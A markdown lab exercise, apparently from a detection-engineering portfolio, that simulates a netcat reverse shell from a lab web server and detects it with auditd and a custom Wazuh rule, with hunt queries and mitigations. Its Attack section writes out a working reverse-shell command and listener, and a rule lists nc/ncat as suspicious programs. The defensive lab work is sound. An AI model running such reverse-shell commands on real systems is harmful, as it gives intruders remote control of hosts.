# Detecting reverse-shell tooling on Linux

| | |
|---|---|
| **Tactic** | Execution |
| **Technique** | T1059.004 Unix Shell |
| **Attacker** | Parrot OS (10.10.10.5) |

> ⚠️ Lab only. Run this exclusively against the isolated lab network described in [01-architecture](../docs/01-architecture.md).

## Objective
Simulate an attacker using netcat for a reverse shell from ubuntu-web01, and detect it with auditd and the custom CDB-list rule 100210.

## Attack
```bash
# On Parrot (listener)
nc -lvnp 4444
# On ubuntu-web01 as a normal user (simulating post-exploitation)
nc 10.10.10.5 4444 -e /bin/bash     # or: ncat 10.10.10.5 4444 -e /bin/bash
```

## Expected detection
| Rule | Expected |
|---|---|
| 80792 | Audit: command executed (from the `audit-wazuh-c` key) |
| **100210** | Custom: `nc`/`ncat` is on the suspicious-programs list (value `red`), level 12 |

## Hunt
```
rule.id:100210
```
Check `data.audit.exe`, `data.audit.cwd` and `data.audit.auid` to see who ran it and from where.

## Mitigation
- Remove netcat and compilers from production servers.
- Restrict egress from servers: a web server rarely needs outbound connections to arbitrary ports.
- Tune: add `match_key_value` severity tiers (red vs yellow) as separate rules.

## My results  <!-- fill in after running the exercise -->

- **Date run:**
- **Detected?** ☐ Yes ☐ Partially ☐ No
- **Rule IDs that fired:**
- **Time from attack to alert:**
- **Screenshots:** `evidence/05-reverse-shell-detection/` (attack terminal, Wazuh alert, alert JSON)
- **What I learned / what I'd tune:**
